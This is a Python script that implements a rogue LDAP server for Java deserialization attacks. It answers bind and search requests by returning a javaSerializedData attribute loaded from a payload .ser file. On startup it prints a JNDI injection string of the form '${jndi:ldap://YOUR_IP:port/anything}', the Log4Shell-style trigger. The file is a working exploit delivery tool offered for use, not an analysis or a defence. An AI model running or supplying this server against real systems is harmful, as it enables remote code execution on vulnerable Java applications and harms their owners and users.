#!/usr/bin/env python3
"""Minimal LDAP server that returns javaSerializedData from a .ser file.
Usage: python3 ldap_deser.py <port> <payload.ser>
Change IP on line 147 if 0.0.0.0 doesn't work for some reason
"""
import socket, sys, struct

def ber_len_encode(l):
    if l < 0x80:
        return bytes([l])
    elif l < 0x100:
        return bytes([0x81, l])
    elif l < 0x10000:
        return bytes([0x82]) + struct.pack('>H', l)
    else:
        return bytes([0x84]) + struct.pack('>I', l)

def ber_seq(tag, *parts):
    body = b''.join(parts)
    return bytes([tag]) + ber_len_encode(len(body)) + body

def ber_int(val):
    if val < 0x80:
        return bytes([0x02, 0x01, val])
    elif val < 0x8000:
        return bytes([0x02, 0x02]) + struct.pack('>H', val)
    else:
        return bytes([0x02, 0x04]) + struct.pack('>I', val)

def ber_enum(val):
    return bytes([0x0a, 0x01, val])

def ber_str(tag, s):
    if isinstance(s, str):
        s = s.encode()
    return bytes([tag]) + ber_len_encode(len(s)) + s

def parse_ber_len(data, pos):
    b = data[pos]; pos += 1
    if b < 0x80:
        return b, pos
    n = b & 0x7f
    l = int.from_bytes(data[pos:pos+n], 'big')
    return l, pos + n

def parse_messages(data):
    """Split raw bytes into individual BER-encoded LDAP messages."""
    msgs = []
    pos = 0
    while pos < len(data):
        if data[pos] != 0x30:
            break
        start = pos
        pos += 1
        msg_len, pos = parse_ber_len(data, pos)
        pos += msg_len
        msgs.append(data[start:pos])
    return msgs

def parse_message(msg):
    """Return (msg_id, operation_tag, operation_body_start) from a message."""
    pos = 0
    if msg[pos] != 0x30:
        return 0, 0, 0
    pos += 1
    _, pos = parse_ber_len(msg, pos)
    # msg id
    if msg[pos] != 0x02:
        return 0, 0, 0
    pos += 1
    id_len = msg[pos]; pos += 1
    msg_id = int.from_bytes(msg[pos:pos+id_len], 'big')
    pos += id_len
    op_tag = msg[pos]
    return msg_id, op_tag, pos

def build_bind_response(msg_id):
    return ber_seq(0x30,
        ber_int(msg_id),
        ber_seq(0x61, ber_enum(0), ber_str(0x04, ""), ber_str(0x04, ""))
    )

def build_search_result(msg_id, payload):
    dn = ber_str(0x04, "o=Hit")
    attr1 = ber_seq(0x30,
        ber_str(0x04, "javaClassName"),
        ber_seq(0x31, ber_str(0x04, "java.lang.String"))
    )
    attr2 = ber_seq(0x30,
        ber_str(0x04, "javaSerializedData"),
        ber_seq(0x31, ber_str(0x04, payload))
    )
    attrs = ber_seq(0x30, attr1, attr2)
    entry = ber_seq(0x30, ber_int(msg_id), ber_seq(0x64, dn, attrs))
    done = ber_seq(0x30, ber_int(msg_id),
        ber_seq(0x65, ber_enum(0), ber_str(0x04, ""), ber_str(0x04, ""))
    )
    return entry + done

def handle_client(conn, addr, payload):
    print(f"[*] Connection from {addr[0]}:{addr[1]}")
    try:
        buf = b''
        while True:
            data = conn.recv(8192)
            if not data:
                break
            buf += data
            msgs = parse_messages(buf)
            if not msgs:
                continue
            consumed = sum(len(m) for m in msgs)
            buf = buf[consumed:]

            for msg in msgs:
                msg_id, op_tag, _ = parse_message(msg)
                if op_tag == 0x60:  # BindRequest
                    print(f"[*] Bind request (msg {msg_id})")
                    conn.sendall(build_bind_response(msg_id))
                elif op_tag == 0x63:  # SearchRequest
                    print(f"[*] Search request (msg {msg_id}) — sending payload ({len(payload)} bytes)")
                    conn.sendall(build_search_result(msg_id, payload))
                elif op_tag == 0x50:  # AbandonRequest
                    print(f"[*] Abandon request (msg {msg_id}) — ignoring")
                elif op_tag == 0x42:  # UnbindRequest
                    print(f"[*] Unbind request")
                    return
                else:
                    print(f"[*] Unknown op 0x{op_tag:02x} (msg {msg_id})")
    except Exception as e:
        print(f"[!] Error: {e}")
    finally:
        conn.close()
        print(f"[*] Connection closed")

def main():
    if len(sys.argv) != 3:
        print(f"Usage: {sys.argv[0]} <port> <payload.ser>")
        sys.exit(1)
    port = int(sys.argv[1])
    with open(sys.argv[2], 'rb') as f:
        payload = f.read()
    print(f"[*] Loaded payload: {sys.argv[2]} ({len(payload)} bytes)")
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    #Change IP if needed
    srv.bind(('0.0.0.0', port))
    srv.listen(5)
    print(f"[*] LDAP server on :{port}")
    print(f"[*] Inject: ${{jndi:ldap://YOUR_IP:{port}/anything}}")
    while True:
        conn, addr = srv.accept()
        handle_client(conn, addr, payload)

if __name__ == '__main__':
    main()
